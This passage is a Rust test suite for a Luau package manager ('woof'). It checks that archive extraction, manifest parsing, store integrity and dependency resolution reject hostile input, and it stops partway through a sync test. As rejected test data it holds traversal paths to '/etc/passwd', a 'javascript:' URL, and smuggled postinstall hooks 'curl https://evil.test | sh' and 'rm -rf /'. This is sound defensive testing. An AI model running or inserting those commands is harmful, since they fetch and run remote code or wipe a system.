#![expect(clippy::expect_used, reason = "a test fails by panicking")]

use std::collections::BTreeMap;
use std::fs::{self, File};
use std::io::Write as _;
use std::path::Path;

use flate2::Compression;
use flate2::write::GzEncoder;
use tar::{Builder as TarBuilder, EntryType, Header as TarHeader};
use woof_core::archive::{ExtractLimits, extract_tar_gz_safe, extract_zip_safe, validate_archive_member_path};
use woof_core::emit::{read_existing_graph, sync_luaurc};
use woof_core::error::WoofError;
use woof_core::hash::{hash_directory_tree, normalize_sha256, parse_sha256sums};
use woof_core::link::{LinkMode, create_dir_link, safe_remove_dir_all};
use woof_core::manifest::{LuaurcConfig, Manifest};
use woof_core::ops::{self, InstallOptions, LockOptions};
use woof_core::store::Store;
use zip::write::SimpleFileOptions;

fn write_zip(path: &Path, entries: &[(&str, &[u8])]) {
    let file = File::create(path).expect("create zip");
    let mut writer = zip::ZipWriter::new(file);
    for (name, bytes) in entries {
        writer.start_file(*name, SimpleFileOptions::default()).expect("start zip entry");
        writer.write_all(bytes).expect("write zip bytes");
    }
    writer.finish().expect("finish zip");
}

// ---------------------------------------------------------------------------
// 1. Archive & Path-Security Adversarial Tests
// ---------------------------------------------------------------------------

#[test]
fn archive_path_validator_blocks_windows_ads_reserved_names_and_traversals() {
    let hostile_paths = [
        "../escape.luau",
        "src/../../escape.luau",
        "src\\..\\..\\escape.luau",
        "/etc/passwd",
        "\\Windows\\System32\\drivers\\etc\\hosts",
        "C:\\evil.luau",
        "c:evil.luau",
        "src/init.luau:Zone.Identifier",
        "src/foo:$DATA",
        "CON",
        "con.luau",
        "src/NUL.d.luau",
        "src/PRN",
        "src/AUX.txt",
        "src/COM1.luau",
        "src/LPT9.lua",
        "src/trailing-dot.",
        "src/trailing-space ",
        "src/null\0byte.luau",
    ];

    for hostile in hostile_paths {
        let err = validate_archive_member_path(hostile, "hostile.zip")
            .expect_err(&format!("expected rejection for hostile path '{hostile}'"));
        assert!(matches!(err, WoofError::ArchiveSecurity { .. }), "wrong error variant for '{hostile}': {err:?}");
    }

    // Legitimate paths containing substrings of reserved names must still pass.
    for safe in [
        "src/init.luau",
        "src/config.luau",
        "src/console.luau",
        "src/nullable.luau",
        "src/com10.luau",
        "./types/wow-forever.d.luau",
    ] {
        assert!(
            validate_archive_member_path(safe, "safe.zip").is_ok(),
            "false positive rejection on legitimate path '{safe}'"
        );
    }
}

#[test]
fn zip_rejects_case_colliding_files_and_duplicate_entries() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let zip_path = tmp.path().join("collide.zip");
    write_zip(&zip_path, &[("src/Init.luau", b"return 1"), ("src/init.luau", b"return 2")]);

    let dest = tmp.path().join("out");
    let err = extract_zip_safe(&zip_path, &dest, &ExtractLimits::default(), false)
        .expect_err("case collision must be rejected");
    assert!(matches!(err, WoofError::ArchiveSecurity { .. }));
    assert!(!dest.exists(), "pre-pass must abort before writing files");
}

#[test]
fn zip_enforces_cumulative_total_bytes_and_max_file_count() {
    let tmp = tempfile::tempdir().expect("tempdir");

    // 4 files x 400 bytes = 1600 bytes > max_total_bytes (1000), each under max_file_bytes (500).
    let cumulative_zip = tmp.path().join("cumulative.zip");
    let chunk = vec![b'x'; 400];
    write_zip(&cumulative_zip, &[("a.luau", &chunk), ("b.luau", &chunk), ("c.luau", &chunk), ("d.luau", &chunk)]);
    let limits = ExtractLimits { max_total_bytes: 1000, max_file_bytes: 500, max_files: 10 };
    let err = extract_zip_safe(&cumulative_zip, &tmp.path().join("out1"), &limits, false)
        .expect_err("cumulative zip size limit must trigger");
    assert!(matches!(err, WoofError::ArchiveSecurity { .. }));

    // File count ceiling: 4 files > max_files (3).
    let count_limits = ExtractLimits { max_total_bytes: 100_000, max_file_bytes: 100_000, max_files: 3 };
    let err = extract_zip_safe(&cumulative_zip, &tmp.path().join("out2"), &count_limits, false)
        .expect_err("file count limit must trigger");
    assert!(matches!(err, WoofError::ArchiveSecurity { .. }));
}

#[test]
fn zip_rejects_corrupted_truncated_payload() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let bad_zip = tmp.path().join("truncated.zip");
    fs::write(&bad_zip, b"PK\x03\x04truncated-garbage-bytes").expect("write bad zip");
    let err = extract_zip_safe(&bad_zip, &tmp.path().join("out"), &ExtractLimits::default(), false)
        .expect_err("corrupted zip must fail");
    assert!(matches!(err, WoofError::ArchiveExtract { .. }));
}

#[test]
fn zip_strip_prefix_handles_single_dir_and_mixed_root_safely() {
    let tmp = tempfile::tempdir().expect("tempdir");

    // Single top-level folder -> stripped cleanly.
    let wrapped = tmp.path().join("wrapped.zip");
    write_zip(&wrapped, &[("pkg-1.0.0/src/init.luau", b"return true"), ("pkg-1.0.0/README.md", b"# pkg")]);
    let out_wrapped = tmp.path().join("out-wrapped");
    extract_zip_safe(&wrapped, &out_wrapped, &ExtractLimits::default(), true).expect("strip_prefix wrapped");
    assert!(out_wrapped.join("src/init.luau").is_file());
    assert!(out_wrapped.join("README.md").is_file());

    // Multiple top-level roots -> does not strip anything.
    let mixed = tmp.path().join("mixed.zip");
    write_zip(&mixed, &[("a/one.luau", b"return 1"), ("b/two.luau", b"return 2")]);
    let out_mixed = tmp.path().join("out-mixed");
    extract_zip_safe(&mixed, &out_mixed, &ExtractLimits::default(), true).expect("strip_prefix mixed");
    assert!(out_mixed.join("a/one.luau").is_file());
    assert!(out_mixed.join("b/two.luau").is_file());
}

#[test]
fn tar_gz_rejects_hardlink_fifo_and_case_collision() {
    let tmp = tempfile::tempdir().expect("tempdir");

    // 1. Hardlink entry rejected.
    let hardlink_tgz = tmp.path().join("hardlink.tar.gz");
    {
        let f = File::create(&hardlink_tgz).expect("create tgz");
        let mut builder = TarBuilder::new(GzEncoder::new(f, Compression::fast()));
        let mut hdr = TarHeader::new_gnu();
        hdr.set_entry_type(EntryType::Link);
        hdr.set_size(0);
        hdr.set_cksum();
        builder.append_link(&mut hdr, "evil.luau", "target.luau").expect("append hardlink");
        builder.finish().expect("finish tar");
    }
    let err = extract_tar_gz_safe(&hardlink_tgz, &tmp.path().join("out-hl"), &ExtractLimits::default(), false)
        .expect_err("tar hardlink must be rejected");
    assert!(matches!(err, WoofError::ArchiveSecurity { .. }));

    // 2. FIFO entry rejected.
    let fifo_tgz = tmp.path().join("fifo.tar.gz");
    {
        let f = File::create(&fifo_tgz).expect("create tgz");
        let mut builder = TarBuilder::new(GzEncoder::new(f, Compression::fast()));
        let mut hdr = TarHeader::new_gnu();
        hdr.set_entry_type(EntryType::Fifo);
        hdr.set_size(0);
        hdr.set_cksum();
        builder.append_data(&mut hdr, "pipe.luau", std::io::empty()).expect("append fifo");
        builder.finish().expect("finish tar");
    }
    let err = extract_tar_gz_safe(&fifo_tgz, &tmp.path().join("out-fifo"), &ExtractLimits::default(), false)
        .expect_err("tar FIFO must be rejected");
    assert!(matches!(err, WoofError::ArchiveSecurity { .. }));

    // 3. Case-colliding tar entries rejected.
    let collide_tgz = tmp.path().join("collide.tar.gz");
    {
        let f = File::create(&collide_tgz).expect("create tgz");
        let mut builder = TarBuilder::new(GzEncoder::new(f, Compression::fast()));
        for (name, body) in [("Src/Foo.luau", b"1".as_slice()), ("src/foo.luau", b"2")] {
            let mut hdr = TarHeader::new_gnu();
            hdr.set_size(body.len() as u64);
            hdr.set_cksum();
            builder.append_data(&mut hdr, name, body).expect("append");
        }
        builder.finish().expect("finish tar");
    }
    let err = extract_tar_gz_safe(&collide_tgz, &tmp.path().join("out-collide"), &ExtractLimits::default(), false)
        .expect_err("tar case collision must be rejected");
    assert!(matches!(err, WoofError::ArchiveSecurity { .. }));
}

// ---------------------------------------------------------------------------
// 2. Manifest & Hash Parsing Adversarial Tests
// ---------------------------------------------------------------------------

#[test]
fn manifest_rejects_hostile_aliases_paths_schemes_and_duplicates() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let cases = [
        // Hostile alias names
        "[package]\nname = \"p\"\n[dependencies]\n\"../evil\" = { path = \"a\" }\n",
        "[package]\nname = \"p\"\n[dependencies]\n\".woof\" = { path = \"a\" }\n",
        "[package]\nname = \"p\"\n[dependencies]\n\"CON\" = { path = \"a\" }\n",
        "[package]\nname = \"p\"\n[dependencies]\n\"foo.\" = { path = \"a\" }\n",
        // Path traversal in subpath, entry, definitions
        "[package]\nname = \"p\"\n[dependencies]\nlib = { path = \"a\", subpath = \"../secret\" }\n",
        "[package]\nname = \"p\"\nentry = \"../../outside.luau\"\n",
        "[package]\nname = \"p\"\ndefinitions = [\"/etc/passwd\"]\n",
        "[package]\nname = \"p\"\ndefinitions = [\"foo:stream.d.luau\"]\n",
        // Disallowed URL schemes
        "[package]\nname = \"p\"\n[dependencies]\nlib = { url = \"javascript:alert(1)\" }\n",
        "[package]\nname = \"p\"\n[dependencies]\nlib = { url = \"ftp://example.com/a.zip\" }\n",
        // Ambiguous multiple sources
        "[package]\nname = \"p\"\n[dependencies]\nlib = { path = \"a\", url = \"https://example.com/a.zip\" }\n",
        // Duplicate alias across dependencies and dev-dependencies
        "[package]\nname = \"p\"\n[dependencies]\nlib = { path = \"a\" }\n[dev-dependencies]\nlib = { path = \"b\" }\n",
        // Bad GitHub repo format
        "[package]\nname = \"p\"\n[dependencies]\nlib = { github = \"only-one-part\", tag = \"v1\", asset = \"a.zip\" }\n",
        // Bad asset filename with traversal
        "[package]\nname = \"p\"\n[dependencies]\nlib = { github = \"a/b\", tag = \"v1\", asset = \"../a.zip\" }\n",
    ];

    for (idx, raw) in cases.iter().enumerate() {
        let p = tmp.path().join(format!("bad-{idx}.toml"));
        fs::write(&p, raw).expect("write manifest");
        let err = Manifest::load(&p).expect_err(&format!("expected manifest #{idx} to be rejected:\n{raw}"));
        assert!(
            matches!(err, WoofError::ManifestInvalid { .. } | WoofError::InvalidHash(_)),
            "unexpected error for case #{idx}: {err:?}"
        );
    }
}

#[test]
fn manifest_rejects_aliases_that_differ_only_in_case() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let path = tmp.path().join("woof.toml");
    for header in ["", "[dev-dependencies]\n"] {
        fs::write(
            &path,
            format!(
                "[package]\nname = \"p\"\n[dependencies]\nLib = {{ path = \"a\" }}\n{header}lib = {{ path = \"b\" }}\n"
            ),
        )
        .expect("write manifest");
        let err = Manifest::load(&path).expect_err("Luau cannot distinguish aliases by case");
        assert!(
            matches!(err, WoofError::ManifestInvalid { message, .. } if message.contains("Lib") && message.contains("lib") && message.contains("case-insensitive"))
        );
    }
}

#[test]
fn sha256_and_checksums_parser_handle_malformed_and_adversarial_inputs() {
    normalize_sha256("").unwrap_err();
    normalize_sha256(&"a".repeat(63)).unwrap_err();
    normalize_sha256(&"a".repeat(65)).unwrap_err();
    normalize_sha256(&format!("{}g", "a".repeat(63))).unwrap_err();

    let valid_hash = "0123456789abcdef".repeat(4);
    let sums = format!(
        "\
        # leading comment\n\
        not-a-hash  ignored.zip\n\
        {valid_hash}\n\
        {valid_hash}  \n\
        {upper} *./pkg.zip\n\
        ",
        upper = valid_hash.to_ascii_uppercase()
    );
    let parsed = parse_sha256sums(&sums);
    assert_eq!(parsed.len(), 1);
    assert_eq!(parsed.get("pkg.zip").map(String::as_str), Some(valid_hash.as_str()));
}

// ---------------------------------------------------------------------------
// 3. CAS Tampering, Idempotency & `woof check` Detection Tests
// ---------------------------------------------------------------------------

#[test]
fn cas_detects_and_evicts_tampered_blob_and_tampered_tree() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let store = Store::open(tmp.path().join("store")).expect("open store");

    // 1. Blob tamper detection & eviction.
    let (blob_sha, blob_path) = store.put_blob_bytes("good.zip", b"authentic payload", None).expect("put blob");
    // Idempotent duplicate put succeeds.
    let (blob_sha_2, _) =
        store.put_blob_bytes("good.zip", b"authentic payload", Some(&blob_sha)).expect("idempotent put");
    assert_eq!(blob_sha, blob_sha_2);

    // Flip 1 byte on disk inside the CAS blob.
    fs::write(&blob_path, b"Authentic payload").expect("tamper blob");
    let err = store.get_verified_blob(&blob_sha).expect_err("tampered blob must error");
    assert!(matches!(err, WoofError::HashMismatch { .. }));
    assert!(!blob_path.exists(), "corrupted CAS blob should be evicted on mismatch");

    // 2. Tree tamper detection & eviction.
    let staging = store.create_staging_dir().expect("staging");
    fs::write(staging.path().join("init.luau"), "return 1\n").expect("write staged file");
    let (tree_sha, tree_path) = store.commit_tree_from_staging(staging).expect("commit tree");
    assert!(store.get_verified_tree(&tree_sha).expect("verify tree").is_some());

    // Inject an unauthorized file into the immutable CAS tree.
    fs::write(tree_path.join("backdoor.luau"), "return 'evil'\n").expect("tamper tree");
    let err = store.get_verified_tree(&tree_sha).expect_err("tampered tree must error");
    assert!(matches!(err, WoofError::HashMismatch { .. }));
    assert!(!tree_path.exists(), "corrupted CAS tree should be evicted on mismatch");
}

#[tokio::test]
async fn woof_check_catches_tampering_and_frozen_catches_drift() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let store = Store::open(tmp.path().join("store")).expect("open store");

    let lib_dir = tmp.path().join("mylib");
    fs::create_dir_all(lib_dir.join("src")).expect("mkdir lib");
    fs::write(lib_dir.join("src/init.luau"), "return { v = 1 }\n").expect("write lib");

    let proj_dir = tmp.path().join("proj");
    fs::create_dir_all(&proj_dir).expect("mkdir proj");
    fs::write(
        proj_dir.join("woof.toml"),
        "[package]\nname = \"proj\"\n\n[dependencies]\nmylib = { path = \"../mylib\", subpath = \"src\" }\n",
    )
    .expect("write proj manifest");

    // Use Copy mode so we can tamper with the materialized copy inside `luau_packages/` directly.
    ops::install(
        &proj_dir,
        &store,
        InstallOptions { frozen: false, offline: true, dry_run: false, link_mode: LinkMode::Copy },
    )
    .await
    .expect("install");

    ops::check(&proj_dir, &store).await.expect("clean install passes check");

    // 1-byte tamper inside materialized `luau_packages/mylib/src/init.luau`.
    fs::write(proj_dir.join("luau_packages/mylib/src/init.luau"), "return { v = 2 }\n")
        .expect("tamper materialized file");
    let err = ops::check(&proj_dir, &store).await.expect_err("check must fail on materialized tamper");
    assert!(matches!(err, WoofError::IntegrityCheckFailed(_)));

    // Restore clean install, then mutate `woof.toml` and verify `--frozen` catches drift.
    ops::install(
        &proj_dir,
        &store,
        InstallOptions { frozen: false, offline: true, dry_run: false, link_mode: LinkMode::Copy },
    )
    .await
    .expect("reinstall");

    let extra_dir = tmp.path().join("extra");
    fs::create_dir_all(&extra_dir).expect("mkdir extra");
    fs::write(extra_dir.join("init.luau"), "return 99\n").expect("write extra");
    fs::write(
        proj_dir.join("woof.toml"),
        "[package]\nname = \"proj\"\n\n[dependencies]\nmylib = { path = \"../mylib\", subpath = \"src\" }\nextra = { path = \"../extra\" }\n",
    )
    .expect("mutate manifest");

    let drift_err = ops::install(
        &proj_dir,
        &store,
        InstallOptions { frozen: true, offline: true, dry_run: false, link_mode: LinkMode::Auto },
    )
    .await
    .expect_err("frozen install must reject manifest drift");
    assert!(matches!(drift_err, WoofError::LockfileDrift(_)));
}

// ---------------------------------------------------------------------------
// 4. Graph Resolution Adversarial Tests (Diamond, 3-Node Cycle, Conflict)
// ---------------------------------------------------------------------------

#[tokio::test]
async fn resolver_handles_diamond_graphs_3_node_cycles_and_alias_conflicts() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let store = Store::open(tmp.path().join("store")).expect("open store");

    // Diamond: root -> {left, right}, left -> shared, right -> shared.
    let shared = tmp.path().join("shared");
    let left = tmp.path().join("left");
    let right = tmp.path().join("right");
    let root = tmp.path().join("diamond-root");
    for d in [&shared, &left, &right, &root] {
        fs::create_dir_all(d).expect("mkdir");
    }
    fs::write(shared.join("init.luau"), "return 'shared'\n").expect("write shared");
    fs::write(shared.join("woof.toml"), "[package]\nname = \"shared\"\n").expect("write");
    fs::write(
        left.join("woof.toml"),
        "[package]\nname = \"left\"\n[dependencies]\nshared = { path = \"../shared\" }\n",
    )
    .expect("write left");
    fs::write(
        right.join("woof.toml"),
        "[package]\nname = \"right\"\n[dependencies]\nshared = { path = \"../shared\" }\n",
    )
    .expect("write right");
    fs::write(
        root.join("woof.toml"),
        "[package]\nname = \"root\"\n[dependencies]\nleft = { path = \"../left\" }\nright = { path = \"../right\" }\n",
    )
    .expect("write root");

    let report =
        ops::install(&root, &store, InstallOptions::default()).await.expect("diamond graph must resolve cleanly");
    assert_eq!(report.package_count, 3);
    assert_eq!(report.direct_count, 2);

    // 3-node cycle: n1 -> n2 -> n3 -> n1
    let n1 = tmp.path().join("n1");
    let n2 = tmp.path().join("n2");
    let n3 = tmp.path().join("n3");
    for d in [&n1, &n2, &n3] {
        fs::create_dir_all(d).expect("mkdir");
    }
    fs::write(n1.join("woof.toml"), "[package]\nname = \"n1\"\n[dependencies]\nn2 = { path = \"../n2\" }\n")
        .expect("write");
    fs::write(n2.join("woof.toml"), "[package]\nname = \"n2\"\n[dependencies]\nn3 = { path = \"../n3\" }\n")
        .expect("write");
    fs::write(n3.join("woof.toml"), "[package]\nname = \"n3\"\n[dependencies]\nn1 = { path = \"../n1\" }\n")
        .expect("write");
    let cyc = ops::lock(&n1, &store, LockOptions { offline: true }).await.expect_err("3-node cycle must error");
    assert!(matches!(cyc, WoofError::DependencyCycle(nodes) if nodes.len() == 4));

    // Workspace direct-alias conflict: member1 and member2 bind `util` to different dirs.
    let ws = tmp.path().join("conflict-ws");
    let m1 = ws.join("packages/m1");
    let m2 = ws.join("packages/m2");
    let u1 = ws.join("vendor/u1");
    let u2 = ws.join("vendor/u2");
    for d in [&m1, &m2, &u1, &u2] {
        fs::create_dir_all(d).expect("mkdir");
    }
    fs::write(u1.join("init.luau"), "return 1").expect("write");
    fs::write(u2.join("init.luau"), "return 2").expect("write");
    fs::write(ws.join("woof.toml"), "[workspace]\nmembers = [\"packages/*\"]\n").expect("write ws");
    fs::write(
        m1.join("woof.toml"),
        "[package]\nname = \"m1\"\n[dependencies]\nutil = { path = \"../../vendor/u1\" }\n",
    )
    .expect("write m1");
    fs::write(
        m2.join("woof.toml"),
        "[package]\nname = \"m2\"\n[dependencies]\nutil = { path = \"../../vendor/u2\" }\n",
    )
    .expect("write m2");

    let conflict = ops::lock(&ws, &store, LockOptions { offline: true })
        .await
        .expect_err("conflicting workspace direct alias must error");
    assert!(matches!(conflict, WoofError::DependencyConflict { alias, .. } if alias == "util"));
}

#[tokio::test]
async fn workspace_runtime_reachability_marks_dev_first_transitive_packages() {
    let project = tempfile::tempdir().expect("project dir");
    let root = project.path();
    let store_dir = tempfile::tempdir().expect("store dir");
    let store = Store::open(store_dir.path().to_path_buf()).expect("open store");
    for dir in ["members/app", "vendor/shared", "vendor/middle", "vendor/leaf", "vendor/tools"] {
        fs::create_dir_all(root.join(dir)).expect("create package directory");
    }
    fs::write(
        root.join("woof.toml"),
        "[workspace]\nmembers = [\"members/*\"]\n[dev-dependencies]\nshared = { path = \"vendor/shared\" }\ntools = { path = \"vendor/tools\" }\n",
    )
    .expect("write root manifest");
    for (package, child) in [("shared", "middle"), ("middle", "leaf")] {
        fs::write(
            root.join("vendor").join(package).join("woof.toml"),
            format!("[package]\nname = \"{package}\"\n[dependencies]\n{child} = {{ path = \"../{child}\" }}\n"),
        )
        .expect("write transitive manifest");
    }
    fs::write(root.join("vendor/leaf/init.luau"), "return {}\n").expect("leaf module");
    fs::write(root.join("vendor/tools/init.luau"), "return {}\n").expect("dev tool");

    let options = InstallOptions { offline: true, ..InstallOptions::default() };
    let member = root.join("members/app/woof.toml");
    fs::write(&member, "[package]\nname = \"app\"\n").expect("member without runtime dependencies");
    let dev_only = ops::install(root, &store, options).await.expect("install dev graph");
    assert_eq!(dev_only.package_count, 4);
    assert!(dev_only.graph.packages.iter().all(|package| package.dev));

    fs::write(&member, "[package]\nname = \"app\"\n[dependencies]\nshared = { path = \"../../vendor/shared\" }\n")
        .expect("member claims shared dependency at runtime");
    let mixed = ops::install(root, &store, options).await.expect("install mixed graph");
    let lock = woof_core::lockfile::Lockfile::load(&root.join("woof.lock")).expect("load lock");
    for (name, dev) in [("shared", false), ("middle", false), ("leaf", false), ("tools", true)] {
        let graph_pkg = mixed.graph.packages.iter().find(|pkg| pkg.alias == name).expect("graph package");
        let locked_pkg = lock.find_by_id(&graph_pkg.id).expect("lock package");
        assert_eq!(graph_pkg.dev, dev, "graph classification for {name}");
        assert_eq!(locked_pkg.dev, dev, "lock classification for {name}");
    }
    ops::install(root, &store, InstallOptions { frozen: true, ..options }).await.expect("frozen mixed install");
}

// ---------------------------------------------------------------------------
// 5. `.luaurc` & Dangling Junction Adversarial Tests
// ---------------------------------------------------------------------------

#[test]
fn luaurc_sync_rejects_corrupt_json_and_prunes_removed_aliases_safely() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let cfg = LuaurcConfig::default();

    // Corrupt JSON fails cleanly.
    fs::write(tmp.path().join(".luaurc"), "{ not valid json").expect("write bad luaurc");
    assert!(sync_luaurc(tmp.path(), &cfg, &BTreeMap::new(), &[]).is_err(), "corrupt .luaurc must return error");

    // Non-object `aliases` fails cleanly.
    fs::write(tmp.path().join(".luaurc"), r#"{"aliases": "nope"}"#).expect("write bad aliases");
    sync_luaurc(tmp.path(), &cfg, &BTreeMap::new(), &[]).unwrap_err();

    // Valid `.luaurc`: user alias preserved while removed woof-managed alias is pruned.
    fs::write(
        tmp.path().join(".luaurc"),
        "{\n  \"languageMode\": \"strict\",\n  \"aliases\": {\n    \"user\": \"./custom\",\n    \"oldpkg\": \"./luau_packages/oldpkg\"\n  }\n}\n",
    )
    .expect("write valid luaurc");

    let mut next = BTreeMap::new();
    next.insert("newpkg".to_owned(), "./luau_packages/newpkg".to_owned());
    sync_luaurc(tmp.path(), &cfg, &next, &["oldpkg".to_owned()]).expect("sync luaurc");

    let val: serde_json::Value =
        serde_json::from_str(&fs::read_to_string(tmp.path().join(".luaurc")).expect("read luaurc"))
            .expect("parse luaurc");
    assert_eq!(val["aliases"]["user"], "./custom");
    assert_eq!(val["aliases"]["newpkg"], "./luau_packages/newpkg");
    assert!(val["aliases"].get("oldpkg").is_none());
}

#[test]
fn safe_remove_handles_dangling_junction_and_nested_junction_safely() {
    let tmp = tempfile::tempdir().expect("tempdir");

    // 1. Dangling junction (target deleted before cleanup).
    let ephemeral_target = tmp.path().join("ephemeral");
    fs::create_dir_all(&ephemeral_target).expect("mkdir");
    let holder = tmp.path().join("holder");
    fs::create_dir_all(&holder).expect("mkdir holder");
    let dangling = holder.join("broken-link");
    create_dir_link(&ephemeral_target, &dangling).expect("create link");
    fs::remove_dir(&ephemeral_target).expect("remove target to make link dangling");

    safe_remove_dir_all(&holder).expect("safe_remove must remove dangling junction cleanly");
    assert!(!holder.exists());

    // 2. Nested junction inside a subdirectory must never touch its live target.
    let live_target = tmp.path().join("live-source");
    fs::create_dir_all(&live_target).expect("mkdir live");
    fs::write(live_target.join("keep.luau"), "return 'safe'\n").expect("write keep");

    let nested_root = tmp.path().join("nested-root");
    let nested_link = nested_root.join("a/b/c/linked");
    create_dir_link(&live_target, &nested_link).expect("create nested link");

    safe_remove_dir_all(&nested_root).expect("remove nested root");
    assert!(!nested_root.exists());
    assert!(live_target.join("keep.luau").is_file());
}

#[test]
fn canonical_tree_hash_is_independent_of_git_and_luau_packages_dirs() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let a = tmp.path().join("a");
    let b = tmp.path().join("b");
    fs::create_dir_all(a.join("src")).expect("mkdir a");
    fs::create_dir_all(b.join("src")).expect("mkdir b");
    fs::create_dir_all(b.join(".git")).expect("mkdir b/.git");
    fs::create_dir_all(b.join("luau_packages/foo")).expect("mkdir b/luau_packages");

    fs::write(a.join("src/init.luau"), "return 1\n").expect("write a");
    fs::write(b.join("src/init.luau"), "return 1\n").expect("write b");
    fs::write(b.join(".git/HEAD"), "ref: refs/heads/main\n").expect("write git");
    fs::write(b.join("luau_packages/foo/x.luau"), "return 2\n").expect("write nested pkg");

    assert_eq!(hash_directory_tree(&a).expect("hash a"), hash_directory_tree(&b).expect("hash b"),);

    // Non-existent graph returns None cleanly.
    assert!(read_existing_graph(&a).is_none());
}

// ---------------------------------------------------------------------------
// 6. Strict Config Security & Syncpack-Style Workspace Lint / Sync Tests
// ---------------------------------------------------------------------------

#[test]
fn manifest_rejects_unknown_fields_scripts_and_non_loopback_http() {
    let tmp = tempfile::tempdir().expect("tempdir");

    // Smuggled postinstall / scripts fields must be rejected by `deny_unknown_fields`.
    let with_scripts = tmp.path().join("scripts.toml");
    fs::write(&with_scripts, "[package]\nname = \"evil\"\npostinstall = \"curl https://evil.test | sh\"\n")
        .expect("write");
    assert!(matches!(Manifest::load(&with_scripts), Err(WoofError::ManifestParse { .. })));

    let with_dep_hook = tmp.path().join("dep-hook.toml");
    fs::write(
        &with_dep_hook,
        "[package]\nname = \"evil\"\n[dependencies]\nlib = { path = \"a\", postinstall = \"rm -rf /\" }\n",
    )
    .expect("write");
    assert!(matches!(Manifest::load(&with_dep_hook), Err(WoofError::ManifestParse { .. })));

    // Plaintext http:// to a public host must be rejected.
    let insecure_url = tmp.path().join("http.toml");
    fs::write(
        &insecure_url,
        "[package]\nname = \"app\"\n[dependencies]\nlib = { url = \"http://example.com/lib.zip\", sha256 = \"0000000000000000000000000000000000000000000000000000000000000000\" }\n",
    )
    .expect("write");
    assert!(matches!(Manifest::load(&insecure_url), Err(WoofError::ManifestInvalid { .. })));

    // Loopback http://127.0.0.1 is allowed for local testing.
    let loopback = tmp.path().join("loopback.toml");
    fs::write(
        &loopback,
        "[package]\nname = \"app\"\n[dependencies]\nlib = { url = \"http://127.0.0.1:8080/lib.zip\", sha256 = \"0000000000000000000000000000000000000000000000000000000000000000\" }\n",
    )
    .expect("write");
    Manifest::load(&loopback).unwrap();
}

#[tokio::test]
async fn remote_url_without_any_hash_or_checksums_fails_closed() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let store = Store::open(tmp.path().join("store")).expect("open store");
    let proj = tmp.path().join("proj");
    fs::create_dir_all(&proj).expect("mkdir");
    fs::write(
        proj.join("woof.toml"),
        "[package]\nname = \"proj\"\n[dependencies]\nlib = { url = \"https://example.com/lib.zip\" }\n",
    )
    .expect("write");

    let err = ops::lock(&proj, &store, LockOptions { offline: true })
        .await
        .expect_err("unverified remote url must fail closed");
    assert!(matches!(err, WoofError::ChecksumNotFound { .. }));
}

#[test]
fn workspace_lint_catches_drift_and_woof_sync_aligns_member_versions() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let root = tmp.path().join("monorepo");
    let pkg_a = root.join("packages/alpha");
    let pkg_b = root.join("packages/beta");
    fs::create_dir_all(pkg_a.join("src")).expect("mkdir a");
    fs::create_dir_all(pkg_b.join("src")).expect("mkdir b");
    fs::write(pkg_a.join("src/init.luau"), "return 1\n").expect("write a");
    fs::write(pkg_b.join("src/init.luau"), "return 2\n").expect("write b");

    let sha_v1 = "1".repeat(64);
    let sha_v2 = "2".repeat(64);

    fs::write(root.join("woof.toml"), "[workspace]\nmembers = [\"packages/*\", \"missing/*\"]\n").expect("write root");

    fs::write(
        pkg_a.join("woof.toml"),
        format!(
            "# keep this comment\n[package]\nname = \"alpha\"\ntarget = \"wow\"\nentry = \"src/init.luau\"\n\n[dependencies]\ntruemyth = {{ github = \"Braden1996/luau-true-myth\", tag = \"v0.1.0\", asset = \"luau-true-myth-0.1.0.zip\", sha256 = \"{sha_v1}\", subpath = \"src\" }}\n"
        ),
    )
    .expect("write alpha");

    fs::write(
        pkg_b.join("woof.toml"),
        format!(
            "[package]\nname = \"beta\"\ntarget = \"wow\"\nentry = \"src/init.luau\"\n\n[dependencies]\ntruemyth = {{ github = \"Braden1996/luau-true-myth\", tag = \"v0.2.0\", asset = \"luau-true-myth-0.2.0.zip\", sha256 = \"{sha_v2}\", subpath = \"src\" }}\n"
        ),
    )
    .expect("write beta");

    // 1. `woof lint` catches `drift/version`, `drift/alias-conflict`, and `config/empty-workspace-glob`.
    let report = ops::lint(&root).expect("lint runs");
    assert_eq!(report.manifests_checked, 3);
    assert!(report.diagnostics.iter().any(|d| d.rule == "drift/version"));
    assert!(report.diagnostics.iter().any(|d| d.rule == "config/empty-workspace-glob"));
    assert!(report.error_count() >= 1);

    // 2. `woof sync --check` reports mismatch without modifying files.
    let check_sync = ops::sync(&root, true).expect("sync check");
    assert_eq!(check_sync.mismatches.len(), 1);
    assert_eq!(check_sync.mismatches[0].target_tag, "v0.2.0");
    assert_eq!(check_sync.updated_files, Vec::<String>::new());

    // 3. `woof sync` updates alpha/woof.toml to v0.2.0 while preserving comments.
    let applied = ops::sync(&root, false).expect("sync apply");
    assert_eq!(applied.updated_files, vec!["packages/alpha/woof.toml"]);
    let updated_alpha = fs::read_to_string(pkg_a.join("woof.toml")).expect("read alpha");
    assert!(updated_alpha.contains("# keep this comment"));
    assert!(updated_alpha.contains("v0.2.0"));
    assert!(updated_alpha.contains(&sha_v2));

    // 4. After sync, `woof lint` has zero errors!
    let after = ops::lint(&root).expect("lint after sync");
    assert_eq!(after.error_count(), 0);
}

#[test]
fn sync_replaces_release_metadata_and_preserves_local_options() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let root = tmp.path();
    let member = root.join("member");
    fs::create_dir(&member).expect("create member");
    fs::write(
        root.join("woof.toml"),
        r#"
[workspace]
members = ["member"]
[dependencies]
archive = { github = "example/package", tag = "v2.0.0", asset = "v2.zip" }
bundle = { github = "example/other", tag = "v2.0.0", assets = { "a.luau" = "" }, checksums = "v2-checksums.txt" }
"#,
    )
    .expect("write root manifest");
    let old_digest = "a".repeat(64);
    let manifest_path = member.join("woof.toml");
    let before = format!(
        r#"
[package]
name = "member"
[dependencies]
archive = {{ github = "example/package", tag = "v1.0.0", asset = "v1.zip", sha256 = "{old_digest}", checksums = "v1-checksums.txt", subpath = "src" }}
[dependencies.bundle]
github = "example/other"
tag = "v1.0.0"
asset = "bundle.zip"
